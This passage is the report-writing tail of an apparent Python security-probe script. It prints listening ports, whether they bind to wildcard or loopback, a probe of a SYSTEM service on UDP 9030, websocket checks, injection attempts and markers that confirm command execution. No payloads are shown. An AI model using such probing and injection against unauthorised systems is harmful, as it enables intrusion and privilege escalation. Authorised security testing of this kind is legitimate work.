        a("    %-4s %-24s pid=%-6d %s" % (r["proto"], r["local"], r["pid"], r["proc"]))
    a("")
    a("--- ports of interest, any owner ---")
    for r in report["interest_ports"]:
        a("    %-4s %-24s pid=%-6d %s %s"
          % (r["proto"], r["local"], r["pid"], r["proc"], r["state"]))
    a("")
    a("--- bind classification (wildcard vs loopback) ---")
    for e in classifications:
        a("    port %-5d %s" % (e["port"], e["bind"]))
        a("        loopback  ok=%-5s %ss %s"
          % (e["loopback"]["ok"], e["loopback"]["secs"], e["loopback"]["err"]))
        for x in e["lan"]:
            a("        lan %-15s ok=%-5s %ss %s"
              % (x["ip"], x["ok"], x["secs"], x["err"]))
    udps = report.get("udp_listeners") or []
    if udps:
        a("")
        a("--- UDP endpoints (%d) : bind type ---" % len(udps))
        for r in udps:
            a("    %-5d %-20s %-28s %s" % (
                r["port"], r["bind"], ",".join(r["addrs"]),
                ",".join(r["owners"])))
            if r.get("SECURITY"):
                a("        SECURITY  %s" % r["SECURITY"])
    exposed_udp = report.get("exposed_local_only_udp") or []
    if exposed_udp:
        a("")
        a("--- EXPOSED UDP services that should be loopback-only ---")
        for r in exposed_udp:
            a("    port %-5d %s  <- %s" % (
                r["port"], ",".join(r["owners"]), r["SECURITY"]))

    mp = report.get("mmpc_probe")
    if mp:
        a("")
        a("--- MMPC UDP 9030 probe (SYSTEM service, design = local IPC bus) ---")
        a("    bind=%s addrs=%s owners=%s" % (
            mp.get("bind"), mp.get("addrs"), mp.get("owners")))
        _lb = mp.get("via_loopback") or {}
        a("    windows_version=%s" % (_lb.get("windows_version"),))
        a("    mmpc_image=%s" % (_lb.get("mmpc_image"),))
        a("    candidate_dirs=%s" % (_lb.get("candidate_dirs"),))
        if _lb.get("bats_before"):
            a("    bats_before: %s" % sorted(_lb["bats_before"]))
        else:
            a("    bats_before: (none)")
        for via_key in ("via_loopback", "via_lan"):
            blk = mp.get(via_key)
            if not blk:
                continue
            a("    [%s] host=%s port=%s" % (via_key, blk["host"], blk["port"]))
            for at in blk["attempts"]:
                a("        %-20s sent=%r" % (at["label"], at["sent"]))
                a("            reply_state=%s reply=%r new_procs=%s" % (
                    at.get("reply_state"), at.get("reply"), at.get("new_procs")))
                if at.get("bats_after") is not None:
                    a("            BATS AFTER: %s" % sorted(at["bats_after"]))
                    for _p, _m in sorted(at["bats_after"].items()):
                        a("                %s size=%s mtime=%s preview=%r" % (
                            _p, _m["size"], _m["mtime"], _m["preview"][:160]))
                if at.get("markers_after"):
                    a("            MARKERS: %s" % [
                        (m["path"], m["content"].strip()[:120])
                        for m in at["markers_after"]])

    if ws_results:
        a("")
        a("--- websocket probe ---")
        for w in ws_results:
            a("    %s:%s -> %r %s"
              % (w["via"], w["port"], w["status_line"], w.get("err", "")))
    if inject_results:
        a("")
        a("--- injection attempts ---")
        for i in inject_results:
            a("    %s:%s %-32s marker=%-5s %s"
              % (i.get("via"), i.get("port"), i.get("variant"),
                 i.get("marker_found"), i.get("err", "")))
    if report["markers"]:
        a("")
        a("!!! MARKERS FOUND (command execution confirmed) !!!")
        for m in report["markers"]:
            a("    %s => %r" % (m["path"], m["content"]))
    a("")
    a("=" * 78)

    text = "\n".join(lines)
    log("")
    log(text)

    write("report.json", json.dumps(report, indent=2, ensure_ascii=False))
    write("report.txt", text + "\n")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except Exception:
        import traceback
        tb = traceback.format_exc()
        log("FATAL:\n" + tb)
        try:
            write("report.txt", "FATAL\n" + tb + "\n")
            write("traceback.txt", tb)
        except Exception:
            pass
        sys.exit(3)

